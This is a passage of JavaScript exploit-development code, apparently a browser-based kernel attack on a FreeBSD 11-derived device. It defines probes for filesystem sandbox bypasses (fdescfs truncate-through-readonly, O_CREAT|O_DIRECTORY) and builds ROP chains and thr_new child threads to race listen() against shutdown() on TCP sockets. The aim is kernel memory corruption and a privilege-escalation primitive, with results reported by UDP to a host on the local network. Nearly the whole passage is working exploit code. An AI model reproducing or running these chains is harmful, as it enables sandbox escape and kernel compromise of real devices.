      A.write64(param + 40, 0x1000);
      var ctid = A.malloc(8);
      A.zero(ctid, 8);
      A.write64(param + 48, ctid);
      return param;
    };
    var p1 = child(h1, mk1);
    var p2 = child(h2, mk2);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(455, [p1, 0x68]));
    A.push(A.syscall(455, [p2, 0x68]));
    A.push(A.syscall(240, [ts, 0]));
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = {
      mk1: { ptr: mk1, size: 8 },
      mk2: { ptr: mk2, size: 8 },
      f1: { ptr: f1 + 0x120, size: 0x10 },
      f2: { ptr: f2 + 0x120, size: 0x10 }
    };
  },

  // ---------------------------------------------------------------
  // Loopback TCP reachability + listen-after-disconnect shape.
  // FreeBSD-SA-26:102 (2026-12-02, after our Sep 2026 kernel) is a
  // memory-corruption LPE from listen(2) racing shutdown(2) on a TCP
  // socket. First question: can WebContent do loopback TCP at all?
  // fds are deterministic in a fresh process (first socket = 5).
  tcp_loopback: function (A) {
    var PORT = 0x8421;
    var stage = A.spec && A.spec.stage;
    var settle = (A.spec && typeof A.spec.settle === 'number') ? A.spec.settle : 2;
    var sa = A.malloc(16);
    A.zero(sa, 16);
    A.write8(sa, 16);
    A.write8(sa + 1, 2);            // AF_INET
    A.write8(sa + 2, (PORT >> 8) & 0xff);
    A.write8(sa + 3, PORT & 0xff);
    A.write8(sa + 4, 127);
    A.write8(sa + 7, 1);
    A.meta.probe_start = A.callsLen() + 1;
    var seq = [
      A.syscall(97, [2, 1, 0]),        // socket(AF_INET, SOCK_STREAM) -> 5
      A.syscall(92, [5, 4, 4]),        // fcntl(5, F_SETFL, O_NONBLOCK)
      A.syscall(104, [5, sa, 16]),     // bind(5)
      A.syscall(106, [5, 1]),          // listen(5)
      A.syscall(97, [2, 1, 0]),        // socket -> 6
      A.syscall(92, [6, 4, 4]),        // fcntl(6, F_SETFL, O_NONBLOCK)
      A.syscall(98, [6, sa, 16]),      // connect(6) -> EINPROGRESS
      A.syscall(134, [6, 2]),          // shutdown(6, SHUT_RDWR)
      A.syscall(106, [6, 1])           // listen(6) after disconnect
    ];
    var ts = function (sec) {
      var t = A.malloc(16);
      A.zero(t, 16);
      A.write64(t, sec);
      return t;
    };
    if (stage === 'finwait2' || stage === 'settle') {
      // Deterministic loopback state: connect to our own listener, let the
      // handshake complete, then either
      //   finwait2: SHUT_WR (FIN, peer ACK -> FIN_WAIT_2), SHUT_RDWR (the
      //             tcp_usrclosed >= FIN_WAIT_2 arm calls soisdisconnected),
      //             listen - the gate; optional tail keeps the process alive
      //             for TT_2MSL.
      //   settle:   one shutdown in ESTABLISHED - arm 1, expected EINVAL.
      for (var i = 0; i < 7; i++) A.push(seq[i]);
      if (settle) A.push(A.syscall(240, [ts(settle), 0])); // handshake completes
      if (stage === 'finwait2') {
        var fseq = [A.syscall(134, [6, 1])];                 // 1: FIN_WAIT_1
        if (settle) fseq.push(A.syscall(240, [ts(settle), 0])); // 2: ACK -> FIN_WAIT_2
        fseq.push(A.syscall(134, [6, 2]));                   // 3: soisdisconnected
        fseq.push(A.syscall(106, [6, 1]));                   // 4: the gate
        if (A.spec && A.spec.tail) fseq.push(A.syscall(240, [ts(A.spec.tail), 0]));
        // spec.stop bisects the chain: 1 = stop after SHUT_WR, 3 = after
        // SHUT_RDWR, 4 = through listen.
        var stop = (A.spec && A.spec.stop) ? Math.min(A.spec.stop, fseq.length) : fseq.length;
        for (var fi = 0; fi < stop; fi++) A.push(fseq[fi]);
      } else {
        A.push(A.syscall(134, [6, 2]));          // settled single shutdown
        A.push(A.syscall(106, [6, 1]));
      }
    } else {
      var n = (A.spec && A.spec.calls) ? A.spec.calls : seq.length;
      for (var si = 0; si < n && si < seq.length; si++) A.push(seq[si]);
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 } };
  },

  // ---------------------------------------------------------------
  // fdescfs truncate-through-readonly (CVE-2026-127745).
  // For each candidate scratch path: create it O_RDWR, write 8 bytes,
  // close, reopen O_RDONLY (expected fd 5, the lowest free slot), then
  // truncate("/dev/fd/5", 0). fdescfs in 11.x has no VOP_ACCESS, so a
  // vulnerable kernel truncates a file the fd may only read. Finally
  // reopen and read the file back: 8 bytes = not truncated, 0 = truncated.
  // All calls are non-blocking; a failed open is harmless.
  fdesc_trunc: function (A) {
    var bases = (A.spec && A.spec.paths) ? A.spec.paths
      : ['/tmp/aggr_probe', 'aggr_probe', '/data/aggr_probe'];
    var paths = [];
    for (var i = 0; i < bases.length; i++) {
      var b = A.malloc(bases[i].length + 1);
      A.zero(b, bases[i].length + 1);
      A.write_string(b, bases[i]);
      paths.push(b);
    }
    var fdpath = A.malloc(16);
    A.zero(fdpath, 16);
    A.write_string(fdpath, '/dev/fd/5');
    var data = A.malloc(8);
    A.write_string(data, 'ABCDEFGH');
    var rb = A.malloc(8);
    for (var j = 0; j < 8; j++) A.write8(rb + j, 0xaa);
    A.meta.probe_start = A.callsLen() + 1;
    for (var k = 0; k < paths.length; k++) {
      A.push(A.syscall(5, [paths[k], 0x202, 0666]));  // open O_CREAT|O_RDWR -> 5
      A.push(A.syscall(4, [5, data, 8]));             // write
      A.push(A.syscall(6, [5]));                      // close
      A.push(A.syscall(5, [paths[k], 0, 0]));         // reopen O_RDONLY -> 5
      A.push(A.syscall(479, [fdpath, 0]));            // truncate /dev/fd/5
      A.push(A.syscall(6, [5]));                      // close
      A.push(A.syscall(5, [paths[k], 0, 0]));         // reopen for readback
      A.push(A.syscall(3, [5, rb, 8]));               // read back
      A.push(A.syscall(6, [5]));
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = { rb: { ptr: rb, size: 8 } };
  },

  // ---------------------------------------------------------------
  // Filesystem survey for the cheap sandbox wideners:
  //   CVE-2026-127746: open(O_CREAT|O_DIRECTORY) skips VOP_ACCESS.
  //   CVE-2026-127745: fdescfs /dev/fd truncate-through-readonly.
  // For each directory path, open it normally (O_DIRECTORY) and then with
  // O_CREAT|O_DIRECTORY. A normal failure followed by a O_CREAT success is
  // the bypass. /dev/fd/0 tells us whether fdescfs is mounted at all.
  fs_survey: function (A) {
    var paths = (A.spec && A.spec.paths) ? A.spec.paths
      : ['/', '/dev', '/dev/fd/0', '/system', '/app0'];
    var bufs = [];
    var mk = function (s) {
      var b = A.malloc(s.length + 1);
      A.zero(b, s.length + 1);
      A.write_string(b, s);
      bufs.push({ s: s, ptr: b });
      return b;
    };
    A.meta.probe_start = A.callsLen() + 1;
    for (var pi = 0; pi < paths.length; pi++) {
      var p = mk(paths[pi]);
      if (paths[pi] === '/dev/fd/0') {
        A.push(A.syscall(5, [p, 0, 0]));            // plain O_RDONLY
      } else {
        A.push(A.syscall(5, [p, 0x20000, 0]));      // O_RDONLY|O_DIRECTORY
        A.push(A.syscall(5, [p, 0x20200, 0]));      // + O_CREAT
      }
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    var pb = {};
    for (var bi = 0; bi < bufs.length; bi++) pb['p' + bi] = { ptr: bufs[bi].ptr, size: bufs[bi].s.length + 1 };
    A.meta.probe_bufs = pb;
  },

  // ---------------------------------------------------------------
  // Loopback TCP reachability for the sendfile/MSG_OOB lead
  // (CVE-2026-127748). Both sockets non-blocking, so accept() cannot
  // hang the page even if connect() is blocked by the sandbox.
  // Fresh-process fds: listener -> 5, client -> 6, accepted -> 7.
  tcp_loop_reach: function (A) {
    var PORT = (A.spec && A.spec.port) ? A.spec.port : 0x8425;
    var sa = A.malloc(16);
    A.zero(sa, 16);
    A.write8(sa, 16);
    A.write8(sa + 1, 2);            // AF_INET
    A.write8(sa + 2, (PORT >> 8) & 0xff);
    A.write8(sa + 3, PORT & 0xff);
    A.write8(sa + 4, 127);
    A.write8(sa + 7, 1);
    A.meta.probe_start = A.callsLen() + 1;
    var seq = [
      A.syscall(97, [2, 1, 0]),      // 0 socket -> 5
      A.syscall(92, [5, 4, 4]),      // 1 fcntl(5, F_SETFL, O_NONBLOCK)
      A.syscall(104, [5, sa, 16]),   // 2 bind(5, 127.0.0.1:PORT)
      A.syscall(106, [5, 4]),        // 3 listen(5, 4)
      A.syscall(97, [2, 1, 0]),      // 4 socket -> 6
      A.syscall(98, [6, sa, 16]),    // 5 connect(6, 127.0.0.1:PORT)
      A.syscall(30, [5, 0, 0])       // 6 accept(5) -> 7 (EAGAIN if none)
    ];
    var n = (A.spec && A.spec.calls) ? A.spec.calls : seq.length;
    for (var i = 0; i < n && i < seq.length; i++) A.push(seq[i]);
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 } };
  },

  // ---------------------------------------------------------------
  // SA-26:102 / CVE-2026-127762: listen(2) after disconnect on a TCP
  // socket recycles the data buffer as the connection queue while TCP is
  // still using it. The accepted socket is the connected one, and the PC
  // connector (tools/tcp_connector.py) queues real data in so_rcv before
  // shutdown so tcp_shutdown has work to do.
  // Measured fd order on this bench: listener -> 5, accepted -> 8
  // (fds 6,7 are held by the KASLR block). All returns are dumped.
  // spec.stage == 'race': thr_new child loops listen(8) while the parent
  // calls shutdown(8) - the concurrent shape.
  tcp_accept_shutdown_listen: function (A) {
    var PORT = (A.spec && A.spec.port) ? A.spec.port : 0x8427;
    var B = 8;
    var sa = A.malloc(16);
    A.zero(sa, 16);
    A.write8(sa, 16);
    A.write8(sa + 1, 2);            // AF_INET
    A.write8(sa + 2, (PORT >> 8) & 0xff);
    A.write8(sa + 3, PORT & 0xff);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(97, [2, 1, 0]));      // socket -> 5
    A.push(A.syscall(104, [5, sa, 16]));   // bind 0.0.0.0:PORT
    A.push(A.syscall(106, [5, 4]));        // listen(5, 4)
    A.push(A.syscall(30, [5, 0, 0]));      // accept -> 8 (PC connects)
    if (A.spec && A.spec.stage === 'finwait2child') {
      // UDP telemetry socket next (deterministic fd 9: listener 5, accepted
      // 8, fds 6/7 held by the KASLR block), then close the original
      // listener so the port has exactly one possible owner afterwards: fd 8.
      // The child sendto()s every return value here, so the gate answer
      // survives a lost dump.
      A.push(A.syscall(97, [2, 2, 0]));    // socket(AF_INET, SOCK_DGRAM) -> 9
      A.push(A.syscall(6, [5]));
    }
    if (A.spec && A.spec.stage === 'peerclose') {
      // The PC closes the connection after sending; TCP then marks the socket
      // disconnected (SS_ISDISCONNECTED), the state 11.0's listen check misses.
      var ts0 = A.malloc(16);
      A.zero(ts0, 16);
      A.write64(ts0, 3);
      A.write64(ts0 + 8, 0);
      A.push(A.syscall(240, [ts0, 0]));     // let FIN arrive / teardown run
      A.push(A.syscall(106, [B, 1]));       // listen(8) after disconnect
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 } };
    } else if (A.spec && A.spec.stage === 'race') {
      var T = native_context.targets;
      var ts = A.malloc(16);
      A.zero(ts, 16);
      A.write64(ts, 2);
      A.write64(ts + 8, 0);
      var STACK = 0x1000;
      var stack = A.malloc(STACK);
      A.zero(stack, STACK);
      var L = stack + STACK - 0x60;
      for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
      var q = 0;
      var em = function (v) { A.write64(L + q, v); q += 8; };
      em(T.pop_rax); em(106);           // listen(
      em(T.pop_rdi); em(B);             //   accepted fd
      em(T.pop_rsi); em(1);             //   backlog
      em(T.syscall_wrapper);
      em(T.pop_rsp); em(L);             // loop
      var param = A.malloc(0x68);
      A.zero(param, 0x68);
      A.write64(param, T.pop_rsp);
      A.write64(param + 16, stack);
      A.write64(param + 24, STACK);
      var tls = A.malloc(0x1000);
      A.zero(tls, 0x1000);
      A.write64(param + 32, tls);        // tls_base: failing listen() can set errno
      A.write64(param + 40, 0x1000);
      var ctid = A.malloc(8);
      A.zero(ctid, 8);
      A.write64(param + 48, ctid);
      A.push(A.syscall(455, [param, 0x68])); // child loops listen(8)
      A.push(A.syscall(134, [B, 2]));        // parent shutdown(8) - the race
      A.push(A.syscall(240, [ts, 0]));       // settle
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 }, ctid: { ptr: ctid, size: 8 } };
    } else if (A.spec && A.spec.stage === 'finwait2') {
      // Reach FIN_WAIT_2 (our FIN sent and ACKed, peer FIN not received), then
      // shutdown(SHUT_RDWR): tcp_usrclosed() sees t_state >= FIN_WAIT_2 and
      // calls soisdisconnected(), setting SS_ISDISCONNECTED while the inp is
      // still alive (no INP_TIMEWAIT/INP_DROPPED). listen() then passes both
      // the inp_flags check and the pre-fix state check. The PC connector
      // must hold the connection open (no close_after) so only the ACK comes.
      var ts1 = A.malloc(16);
      A.zero(ts1, 16);
      A.write64(ts1, 2);
      A.write64(ts1 + 8, 0);
      // Marker channel: the PC connector is the peer of fd 8, so 16-byte
      // records written here arrive before the FIN and survive a console
      // panic. Record: 'M','K', step, 0 x5, 8-byte value (LE).
      var mk0 = A.malloc(16);
      A.zero(mk0, 16);
      A.write8(mk0, 77);
      A.write8(mk0 + 1, 75);
      A.write8(mk0 + 2, 0);             // step 0: accepted fd
      A.write64(mk0 + 8, B);
      var mk1 = A.malloc(16);
      A.zero(mk1, 16);
      A.write8(mk1, 77);
      A.write8(mk1 + 1, 75);
      A.write8(mk1 + 2, 1);             // step 1: about to arm FIN_WAIT
      A.write64(mk1 + 8, B);
      A.push(A.syscall(4, [B, mk0, 16])); // marker: accept fd
      A.push(A.syscall(4, [B, mk1, 16])); // marker: pre SHUT_WR (arm + settle = RDWR arm)
      A.push(A.syscall(134, [B, 1]));   // shutdown(8, SHUT_WR): send FIN
      A.push(A.syscall(240, [ts1, 0])); // peer ACK -> FIN_WAIT_2
      A.push(A.syscall(134, [B, 2]));   // shutdown(8, SHUT_RDWR): soisdisconnected()
      A.push(A.syscall(106, [B, 1]));   // listen(8): expected 0 if vulnerable
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 } };
    } else if (A.spec && A.spec.stage === 'finwait2race') {
      // FIN_WAIT_2 first, then the exact upstream race: a child loops
      // listen(8) while the parent's shutdown(SHUT_RDWR) is still inside
      // tcp_output() after soisdisconnected().
      var f2ts = A.malloc(16);
      A.zero(f2ts, 16);
      A.write64(f2ts, 2);
      A.write64(f2ts + 8, 0);
      var rts = A.malloc(16);
      A.zero(rts, 16);
      A.write64(rts, 2);
      A.write64(rts + 8, 0);
      A.push(A.syscall(134, [B, 1]));     // SHUT_WR -> FIN_WAIT_1
      A.push(A.syscall(240, [f2ts, 0]));  // peer ACK -> FIN_WAIT_2
      var RT = native_context.targets;
      var RSTACK = 0x1000;
      var rstack = A.malloc(RSTACK);
      A.zero(rstack, RSTACK);
      var RL = rstack + RSTACK - 0x60;
      for (var rj = 0; rj < RSTACK; rj += 8) A.write64(rstack + rj, RL);
      var rq = 0;
      var rem = function (v) { A.write64(RL + rq, v); rq += 8; };
      rem(RT.pop_rax); rem(106);         // listen(
      rem(RT.pop_rdi); rem(B);           //   accepted fd
      rem(RT.pop_rsi); rem(1);           //   backlog
      rem(RT.syscall_wrapper);
      rem(RT.pop_rsp); rem(RL);          // loop
      var rparam = A.malloc(0x68);
      A.zero(rparam, 0x68);
      A.write64(rparam, RT.pop_rsp);
      A.write64(rparam + 16, rstack);
      A.write64(rparam + 24, RSTACK);
      var rtls = A.malloc(0x1000);
      A.zero(rtls, 0x1000);
      A.write64(rparam + 32, rtls);
      A.write64(rparam + 40, 0x1000);
      var rctid = A.malloc(8);
      A.zero(rctid, 8);
      A.write64(rparam + 48, rctid);
      A.push(A.syscall(455, [rparam, 0x68])); // child loops listen(8)
      A.push(A.syscall(134, [B, 2]));         // parent: soisdisconnected + tcp_output
      A.push(A.syscall(240, [rts, 0]));       // settle
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 }, ctid: { ptr: rctid, size: 8 } };
    } else if (A.spec && A.spec.stage === 'finwait2child') {
      // The whole FIN_WAIT_2 -> SHUT_RDWR -> listen sequence in a thr_new
      // child, because shutdown(2) wedges the main ROP plan (P76/P101: the
      // TCP call chain is deeper than the pivot stack can carry). The child
      // runs on a real thread stack; the parent only sleeps, so the
      // post-pivot hook can still dump even if the child wedges later.
      // Every child return is stored in RES (16-byte slots: value + tag):
      //   slot 0 marker write   1 SHUT_WR   2 settle   3 SHUT_RDWR
      //   4 getpid pre-listen   5 listen(8, 1)  <- the gate
      //   6 child-B sleep       7 child-B pid (alive after)
      // Child B also re-sends slot 5 after 1.2s: sentinel = listen never
      // returned, 0 = it returned 0, silence = the process died.
      // Vulnerable kernel: slot 5 == 0, socket is TCPS_LISTEN with TT_2MSL
      // armed while so_rcv still holds the PC's queued mbufs.
      var CT = native_context.targets;
      var settleChild = (A.spec.settle !== undefined) ? A.spec.settle : 2;
      var parentWait = (A.spec.wait !== undefined) ? A.spec.wait : settleChild + 3;
      // spec.disconnect: 'rdwr' (default) = SHUT_RDWR, which soshutdown()
      // flushes so_rcv for (sorflush) after tcp_usrclosed has already run;
      // 'wr' = a SECOND SHUT_WR: tcp_usrclosed in FIN_WAIT_2 still calls
      // soisdisconnected, but no flush runs, so the PC's mbufs stay queued in
      // so_rcv when listen() recycles the union.
      var discHow = (A.spec.disconnect === 'wr') ? 1 : 2;
      var cts = A.malloc(16);
      var setTs = function (ptr, secs) {
        A.zero(ptr, 16);
        var sInt = Math.floor(secs);
        A.write64(ptr, sInt);                              // tv_sec
        A.write64(ptr + 8, Math.round((secs - sInt) * 1e9)); // tv_nsec
      };
      setTs(cts, settleChild);
      var wts = A.malloc(16);
      setTs(wts, parentWait);
      var lts = A.malloc(16);
      setTs(lts, (A.spec.tail !== undefined) ? A.spec.tail : 60);
      var mk0 = A.malloc(16);
      A.zero(mk0, 16);
      A.write8(mk0, 77); A.write8(mk0 + 1, 75); A.write8(mk0 + 2, 10);
      var mk1 = A.malloc(16);
      A.zero(mk1, 16);
      A.write8(mk1, 77); A.write8(mk1 + 1, 75); A.write8(mk1 + 2, 11);
      var RES = A.malloc(0x100);
      // 16-byte slots: [value][step tag]. 0xdead sentinels make a stored
      // return of 0 distinguishable from "the child never reached this call",
      // and the tag names the step in the UDP telemetry.
      for (var rj = 0; rj < 0x100; rj += 16) {
        A.write64(RES + rj, 0xdead0000 + rj);
        A.write64(RES + rj + 8, 0x100 + rj / 16);
      }
      // UDP telemetry channel to the PC (fd 9, see the main-chain push).
      var UFD = (A.spec.ufd !== undefined) ? A.spec.ufd : 9;
      var UPORT = (A.spec.uport !== undefined) ? A.spec.uport : 33901;
      var usin = A.malloc(16);
      A.zero(usin, 16);
      A.write8(usin, 16);
      A.write8(usin + 1, 2);                       // AF_INET
      A.write8(usin + 2, (UPORT >> 8) & 0xff);
      A.write8(usin + 3, UPORT & 0xff);
      A.write8(usin + 4, 192); A.write8(usin + 5, 168);
      A.write8(usin + 6, 1);   A.write8(usin + 7, 219);
      // ---- child factory: own stack, TLS, param block and ROP chain ----
      var mkChild = function (steps) {
        var STACK = 0x2000;
        var stack = A.malloc(STACK);
        A.zero(stack, STACK);
        var L = stack + STACK - 0x1000;
        for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
        var q = 0;
        var em = function (v) { A.write64(L + q, v); q += 8; };
        var c = {
          em: em,
          at: function () { return q; },
          sys: function (id, a1, a2, a3, store) {
            em(CT.pop_rax); em(id);
            if (a1 !== undefined) { em(CT.pop_rdi); em(a1); }
            if (a2 !== undefined) { em(CT.pop_rsi); em(a2); }
            if (a3 !== undefined) { em(CT.pop_rdx); em(a3); }
            em(CT.syscall_wrapper);
            em(CT.pop_rdi); em(store);
            em(CT.store_rax);
          },
          // Up to 5 arguments (rdi rsi rdx rcx r8), for setsockopt-style calls.
          sysn: function (id, args, store) {
            var regs = ['pop_rdi', 'pop_rsi', 'pop_rdx', 'pop_rcx', 'pop_r8'];
            em(CT.pop_rax); em(id);
            for (var ai = 0; ai < args.length; ai++) {
              if (args[ai] === undefined) continue;
              em(CT[regs[ai]]); em(args[ai]);
            }
            em(CT.syscall_wrapper);
            if (store !== undefined) {
              em(CT.pop_rdi); em(store);
              em(CT.store_rax);
            }
          },
          udp: function (slot) {
            em(CT.pop_rax); em(133);              // sendto(
            em(CT.pop_rdi); em(UFD);              //   udp fd
            em(CT.pop_rsi); em(RES + slot * 16);  //   record
            em(CT.pop_rdx); em(16);               //   16 bytes
            em(CT.pop_rcx); em(0);                //   flags
            em(CT.pop_r8); em(usin);              //   dest sockaddr
            em(CT.pop_r9); em(16);                //   addrlen
            em(CT.syscall_wrapper);
          },
          // sendto() from an arbitrary user buffer (16 bytes), for readbacks
          // that do not live in RES.
          udp_ptr: function (ptr, len) {
            em(CT.pop_rax); em(133);
            em(CT.pop_rdi); em(UFD);
            em(CT.pop_rsi); em(ptr);
            em(CT.pop_rdx); em(len);
            em(CT.pop_rcx); em(0);
            em(CT.pop_r8); em(usin);
            em(CT.pop_r9); em(16);
            em(CT.syscall_wrapper);
          },
          // Repeat the emitted steps forever by resetting rsp to the loop start.
          loop: function (fn) {
            var start = q;
            fn();
            em(CT.pop_rsp); em(L + start);
          }
        };
        for (var i = 0; i < steps.length; i++) steps[i](c);
        var park = q;
        em(CT.pop_rax); em(240);
        em(CT.pop_rdi); em(lts);
        em(CT.pop_rsi); em(0);
        em(CT.syscall_wrapper);
        em(CT.pop_rsp); em(park);               // park loop
        var param = A.malloc(0x68);
        A.zero(param, 0x68);
        A.write64(param, CT.pop_rsp);
        A.write64(param + 16, stack);
        A.write64(param + 24, STACK);
        var tls = A.malloc(0x1000);
        A.zero(tls, 0x1000);
        A.write64(param + 32, tls);
        A.write64(param + 40, 0x1000);
        var ctid = A.malloc(8);
        A.zero(ctid, 8);
        A.write64(param + 48, ctid);
        return { param: param, ctid: ctid };
      };
      var bts = A.malloc(16);
      setTs(bts, (A.spec.bdelay !== undefined) ? A.spec.bdelay : 1.2);
      // Child A: the FIN_WAIT_2 sequence. Slots: 1 SHUT_WR, 3 SHUT_RDWR,
      // 4 getpid just before listen, 5 listen return <- the gate.
      var aseq = [
        function (c) { c.sys(4, B, mk0, 16, RES + 0); c.udp(0); },          // marker + udp pre-shutdown
        function (c) { c.sys(134, B, 1, undefined, RES + 16); c.udp(1); },   // SHUT_WR
        function (c) { c.sys(240, cts, 0, undefined, RES + 32); },           // settle
        function (c) { c.sys(20, undefined, undefined, undefined, RES + 64); c.udp(4); }, // alive pre-RDWR
        function (c) { c.sys(134, B, discHow, undefined, RES + 48); c.udp(3); }, // SHUT_RDWR or 2nd SHUT_WR
        function (c) { c.sys(106, B, A.spec.backlog || 1, undefined, RES + 80); c.udp(5); }    // listen - the gate
      ];
      // spec.drain: recv() the peer's queued data before the conversion, so
      // so_rcv is empty without sorflush - separates the queued mbufs from
      // the SHUT_RDWR flush side effects (wr crashes, rdwr survives).
      if (A.spec.drain) {
        var dbuf = A.malloc(0x4000);
        A.zero(dbuf, 0x4000);
        aseq.unshift(function (c) { c.sys(3, B, dbuf, 0x4000, RES + 144); c.udp(9); });
      }
      // spec.rcvtimeo: setsockopt(8, SO_RCVTIMEO) right after the conversion.
      // If sb_timeo aliases sol_qlimit, this is the lever that changes the
      // queue limit the reconnect insert checks against (survival sweep).
      if (A.spec.rcvtimeo) {
        var tvto = A.malloc(16);
        A.zero(tvto, 16);
        A.write64(tvto, A.spec.rcvtimeo);
        aseq.push(function (c) { c.sysn(105, [B, 0xffff, 0x1006, tvto, 16], RES + 176); c.udp(11); });
      }
      // spec.rcvlowat: setsockopt(8, SO_RCVLOWAT) after the conversion - the
      // candidate alias of sol_qlen (see the union mapping section).
      if (A.spec.rcvlowat !== undefined) {
        var lvat = A.malloc(16);
        A.zero(lvat, 16);
        A.write64(lvat, A.spec.rcvlowat);
        aseq.push(function (c) { c.sysn(105, [B, 0xffff, 0x1004, lvat, 4], RES + 192); c.udp(12); });
      }
      // spec.rcvlowat_pre: same knob but set on the connected socket right
      // after accept - the post-conversion setsockopt returned -1 (P123), so
      // the value must be planted while fd 8 is still a normal socket and
      // survive into the converted state.
      if (A.spec.rcvlowat_pre !== undefined) {
        var lvpre = A.malloc(16);
        A.zero(lvpre, 16);
        A.write64(lvpre, A.spec.rcvlowat_pre);
        aseq.unshift(function (c) { c.sysn(105, [B, 0xffff, 0x1004, lvpre, 4], RES + 208); c.udp(13); });
      }
      // spec.rcvbuf_pre: setsockopt(8, SO_RCVBUF) while fd 8 is still a normal
      // socket. sb_hiwat/sb_mbmax are accepted by the kernel, unlike lowat.
      if (A.spec.rcvbuf_pre !== undefined) {
        var rbpre = A.malloc(16);
        A.zero(rbpre, 16);
        A.write64(rbpre, A.spec.rcvbuf_pre);
        // readback buffer: optval int + our tag, so the UDP record decodes as
        // tag 0x10f value = the kernel's actual (clamped) SO_RCVBUF
        var rbgot = A.malloc(16);
        A.zero(rbgot, 16);
        A.write64(rbgot + 8, 0x10f);
        var rblen = A.malloc(16);
        A.zero(rblen, 16);
        A.write64(rblen, 4);
        // unshift order is reversed: this emits set, then get, at the front
        aseq.unshift(function (c) { c.sysn(118, [B, 0xffff, 0x1002, rbgot, rblen], RES + 240); c.udp_ptr(rbgot, 16); });
        aseq.unshift(function (c) { c.sysn(105, [B, 0xffff, 0x1002, rbpre, 4], RES + 224); c.udp(14); });
      }
      // spec.after == 'accept': read the (aliased) accept queue right after the
      // conversion. A real fd or a panic is the primitive; -1 means the queue
      // head did not alias a live mbuf chain. F_GETFL first: if O_NONBLOCK is
      // set on fd 8, accept -1 is just EWOULDBLOCK and says nothing about the
      // queue; if not, -1 is a real error from accept1's state checks.
      if (A.spec.after === 'accept') {
        aseq.push(function (c) { c.sys(92, B, 3, undefined, RES + 144); c.udp(9); }); // fcntl F_GETFL
        // spec.nonblock: set O_NONBLOCK before accept. A blocking accept on the
        // converted socket with an empty queue sleeps forever and wedges the
        // whole pivot (no dump, no telemetry); non-blocking turns that into an
        // observable EWOULDBLOCK return in the RES buffer.
        if (A.spec.nonblock) {
          aseq.push(function (c) { c.sys(92, B, 4, 4, RES + 176); c.udp(15); }); // fcntl F_SETFL O_NONBLOCK
        }
        aseq.push(function (c) { c.sys(30, B, 0, 0, RES + 128); c.udp(8); });
      } else if (A.spec.after === 'close') {
        // close(8) on the converted socket: the kernel detach path runs on a
        // socket that is a listener while its tcpcb is still a live
        // connection - the double-free / bad-free candidate.
        aseq.push(function (c) { c.sys(6, B, undefined, undefined, RES + 128); c.udp(8); });
      } else if (A.spec.after === 'read') {
        // read(8) on the converted socket: soreceive runs with so_rcv fields
        // partly overwritten by the listen queue but sb_mb still intact.
        var rbuf = A.malloc(16);
        A.zero(rbuf, 16);
        aseq.push(function (c) { c.sys(3, B, rbuf, 16, RES + 128); c.udp(8); });
      } else if (A.spec.after === 'peekaccept') {
        // MSG_PEEK receive then accept. The peek leaves the data queued but
        // CLAIMED (sb_ccc != 0); if sb_ccc aliases sol_comp.tqh_first, accept
        // then reads a queue head equal to our claimed byte count and
        // dereferences it - a kernel fault at a value we choose, and a
        // PRINTABLE panic instead of the silent triple fault.
        var pbuf = A.malloc(32);
        A.zero(pbuf, 32);
        // recvfrom(fd, buf, len, MSG_PEEK, from=NULL, fromlen ignored)
        aseq.push(function (c) { c.sysn(29, [B, pbuf, 16, 2, 0], RES + 128); c.udp(8); });
        aseq.push(function (c) { c.sys(30, B, 0, 0, RES + 160); c.udp(10); });
      } else if (A.spec.after === 'drainaccept') {
        // Drain the whole queued chain through the data side (sb_cc/sb_mb go
        // to zero, writing over whatever listener fields alias them), then
        // accept: if the queue head was aliased by a sockbuf field that the
        // drain changed, accept's TAILQ integrity checks (ud2 on failure)
        // fire here.
        var dbuf = A.malloc(0x2000);
        A.zero(dbuf, 0x2000);
        aseq.push(function (c) { c.sys(3, B, dbuf, 0x2000, RES + 128); c.udp(8); });
        aseq.push(function (c) { c.sys(30, B, 0, 0, RES + 160); c.udp(10); });
      }
      // Child B: 1.2s later, re-read the shared RES. If A wedged inside
      // listen, slot 5 still holds its sentinel and B's resend proves the
      // process is alive; if B is silent, the process died at listen.
      // spec.race2: B loops listen(8) instead - the upstream race where B
      // converts the socket while A is still in tcp_output() after
      // soisdisconnected(). Each iteration overwrites slot 5.
      var bseq = A.spec.race2 ? [
        function (c) { c.sys(240, bts, 0, undefined, RES + 96); }, // let A finish the disconnect first
        A.spec.loopB
          // spec.loopB: hammer listen(8) so one iteration lands inside A's
          // tcp_usr_shutdown window (soisdisconnected released the socket
          // lock, tcp_output has not run yet).
          ? function (c) { c.loop(function () { c.sys(106, B, A.spec.backlog || 1, undefined, RES + 80); }); }
          : function (c) { c.sys(106, B, A.spec.backlog || 1, undefined, RES + 80); } // ONE conversion, then park
      ] : [
        function (c) { c.sys(240, bts, 0, undefined, RES + 96); },          // sleep
        function (c) { c.sys(20, undefined, undefined, undefined, RES + 112); c.udp(7); }, // alive after
        function (c) { c.udp(5); }                                           // re-send listen slot
      ];
      // Child C (race only): wake 2s later, report aliveness, then call
      // accept(8) on the converted socket. After listen() the accept queue
      // aliases so_rcv, whose mbufs hold the PC's data - accept would treat
      // an mbuf as a socket. A returned fd or a console panic is the
      // primitive; the getpid datagram first separates death from wedge.
      var cts2 = A.malloc(16);
      setTs(cts2, (A.spec.accept_at !== undefined) ? A.spec.accept_at : 2);
      var cseq = [
        function (c) { c.sys(240, cts2, 0, undefined, RES + 96); },
        function (c) { c.sys(20, undefined, undefined, undefined, RES + 112); c.udp(7); },
        function (c) { c.sys(30, B, 0, 0, RES + 128); c.udp(8); }
      ];
      // spec.cstop bisects child A: 1 = marker, 2 = +SHUT_WR, 3 = +sleep,
      // 4 = +SHUT_RDWR, 5 = +pre-listen pid, 6 = +listen (default: all).
